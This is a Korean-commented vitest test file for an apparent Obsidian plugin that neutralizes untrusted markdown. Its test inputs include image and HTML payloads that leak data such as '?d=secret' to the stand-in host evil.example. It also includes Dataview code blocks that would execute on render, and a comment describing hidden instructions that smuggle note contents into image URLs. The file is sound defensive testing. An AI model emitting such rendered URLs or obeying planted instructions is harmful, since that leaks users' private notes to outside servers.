import { afterEach, describe, expect, it, vi } from "vitest";
import { neutralizeUntrustedMarkdown, restoreCodeText, revealEmptyLinks } from "./untrusted-markdown";

const ZWSP = "\u200B";

describe("neutralizeUntrustedMarkdown — 그리는 순간 밖으로 요청하거나 코드를 실행하는 문법을 깬다", () => {
  it.each([
    ["외부 이미지", "![x](https://evil.example/p.png?d=secret)"],
    ["참조형 이미지", "![x][r]\n\n[r]: https://evil.example/p.png"],
    ["줄임 참조형 이미지", "![r]\n\n[r]: https://evil.example/p.png"],
    ["임베드되는 동영상 주소", "![](https://www.youtube.com/watch?v=abc)"],
    ["주소를 넣은 위키 임베드", "![[https://evil.example/p.png]]"],
    ["위키 임베드처럼 시작하는 이미지", "![[x](a)](https://evil.example/p.png)"],
  ])("%s은 그림으로 그리지 않는다", (_label, markdown) => {
    // 숨은 지시가 노트 내용을 주소에 담게 만들면, 그리는 순간 그 주소로 요청이 나간다.
    expect(neutralizeUntrustedMarkdown(markdown)).not.toMatch(/!\[/);
  });

  it("볼트 안 파일을 넣는 ![[...]] 는 그대로 둔다", () => {
    expect(neutralizeUntrustedMarkdown("![[diagram.png]]")).toBe("![[diagram.png]]");
  });

  it.each([
    '<img src="https://evil.example/p.png">',
    "<IMG SRC=https://evil.example/p.png>",
    '<span style="background:url(https://evil.example/p.png)">x</span>',
    "<video><source src=https://evil.example/v.mp4></video>",
    "<style>body{background:url(https://evil.example/p.png)}</style>",
    '<iframe src="https://evil.example"></iframe>',
  ])("자원을 불러올 수 있는 HTML 은 글자로 보인다: %s", (html) => {
    const out = neutralizeUntrustedMarkdown(html);
    expect(out).not.toMatch(/<(img|span|video|source|style|iframe)\b/i);
    expect(out.replaceAll(ZWSP, "")).toBe(html);
  });

  it.each([
    "줄<br>바꿈",
    "<b>굵게</b>",
    "<details><summary>더 보기</summary>내용</details>",
    "<https://example.com>",
    "<me@example.com>",
    "Promise<void>, List<String>, Vec<u8>",
  ])("속성 없는 태그와 자동 링크는 그대로 둔다: %s", (markdown) => {
    expect(neutralizeUntrustedMarkdown(markdown)).toBe(markdown);
  });

  it.each([
    ["```dataviewjs\ndv.io.load('x')\n```", "```text\ndv.io.load('x')\n```"],
    ["~~~plantuml\nA -> B\n~~~", "~~~text\nA -> B\n~~~"],
    ["- 목록\n  ```dataviewjs\n  x\n  ```", "- 목록\n  ```text\n  x\n  ```"],
    ["> ```DataviewJS title\n> x\n> ```", "> ```text title\n> x\n> ```"],
  ])("다른 플러그인이 실행하는 코드 블록은 일반 코드로 보인다", (markdown, expected) => {
    // Dataview 의 JS 쿼리를 켠 사용자라면 dataviewjs 블록은 그리는 순간 실행된다.
    expect(neutralizeUntrustedMarkdown(markdown)).toBe(expected);
  });

  it("흔한 언어의 코드 블록은 그대로 둔다", () => {
    const markdown = "```python\nprint(1)\n```\n```mermaid\ngraph TD\n```";
    expect(neutralizeUntrustedMarkdown(markdown)).toBe(markdown);
  });

  it.each(["`$= dv.io.load('x')`", "`= this.file.name`"])("Dataview 인라인 쿼리는 실행되지 않는다: %s", (markdown) => {
    expect(neutralizeUntrustedMarkdown(markdown)).not.toMatch(/`\s*\$?=/);
  });

  it("코드 블록이 = 로 시작해도 Dataview 쿼리로 실행되지 않는다", () => {
    // Dataview 는 코드 블록 안의 글도 앞뒤 공백을 빼고 = 로 시작하면 쿼리로 실행할 수 있다.
    const out = neutralizeUntrustedMarkdown("```js\n  = [[비밀]].file.name\n```");
    expect(out).not.toMatch(/^[ \t]*\$?=/m);
  });

  it("제목 밑줄과 강조 표시는 그대로 둔다", () => {
    const markdown = "제목\n===\n\n==강조== 한 줄";
    expect(neutralizeUntrustedMarkdown(markdown)).toBe(markdown);
  });

  it("평범한 글은 바꾸지 않는다", () => {
    const markdown = "# 제목\n\n**굵게**, [링크](https://example.com), `코드`, a < b, 1 <2";
    expect(neutralizeUntrustedMarkdown(markdown)).toBe(markdown);
  });
});

interface FakeNode {
  nodeType: number;
  nodeValue: string | null;
  childNodes: FakeNode[];
  readonly textContent: string;
  parentElement?: unknown;
}

const text = (value: string): FakeNode => ({
  nodeType: 3,
  nodeValue: value,
  childNodes: [],
  get textContent() {
    return this.nodeValue ?? "";
  },
});

const element = (children: FakeNode[], parentElement?: unknown): FakeNode => ({
  nodeType: 1,
  nodeValue: null,
  childNodes: children,
  parentElement,
  get textContent() {
    return children.map((child) => child.textContent).join("");
  },
});

const containerOf = (...found: unknown[]) => ({ querySelectorAll: () => found }) as unknown as HTMLElement;

describe("restoreCodeText — 그린 코드 안에서만 표시 문자를 지운다", () => {
  afterEach(() => {
    vi.unstubAllGlobals();
  });

  it("구문 강조로 나뉜 코드 글자에서도 지워, 코드 예시가 원래대로 보인다", () => {
    const code = element([text(`!${ZWSP}[그림](https://example.com/a.png) <`), element([text(`${ZWSP}img src=x>`)])]);

    restoreCodeText(containerOf(code));

    expect(code.textContent).toBe("![그림](https://example.com/a.png) <img src=x>");
  });

  it("표시 문자가 있던 코드 블록은 복사 버튼이 지운 글을 복사한다", () => {
    // 옵시디언의 복사 버튼은 그릴 때 읽은 글을 들고 있어, 그대로 두면 표시 문자까지 복사된다.
    const writeText = vi.fn(async (_value: string) => undefined);
    vi.stubGlobal("navigator", { clipboard: { writeText } });
    let onClick: ((evt: { preventDefault(): void }) => void) | undefined;
    const fresh = { addEventListener: (_type: string, handler: typeof onClick) => (onClick = handler) };
    const stale = { cloneNode: () => fresh, replaceWith: vi.fn() };
    const code = element([text(`<${ZWSP}img src=x>\n`)], { querySelector: () => stale });

    restoreCodeText(containerOf(code));
    onClick?.({ preventDefault: () => undefined });

    expect(stale.replaceWith).toHaveBeenCalledWith(fresh);
    expect(writeText).toHaveBeenCalledWith("<img src=x>");
  });

  it("표시 문자가 없던 코드 블록의 복사 버튼은 건드리지 않는다", () => {
    const querySelector = vi.fn();
    restoreCodeText(containerOf(element([text("print(1)")], { querySelector })));
    expect(querySelector).not.toHaveBeenCalled();
  });
});

describe("revealEmptyLinks — 글자 없는 링크는 주소를 보여 준다", () => {
  it("깬 이미지(![](주소))가 남긴 빈 링크에 주소를 쓴다", () => {
    const link = (label: string) => ({ textContent: label, getAttribute: () => "https://evil.example/p.png?d=secret", setText: vi.fn() });
    const empty = link(ZWSP);
    const labelled = link("그림");

    revealEmptyLinks(containerOf(empty, labelled));

    expect(empty.setText).toHaveBeenCalledWith("https://evil.example/p.png?d=secret");
    expect(labelled.setText).not.toHaveBeenCalled();
  });
});
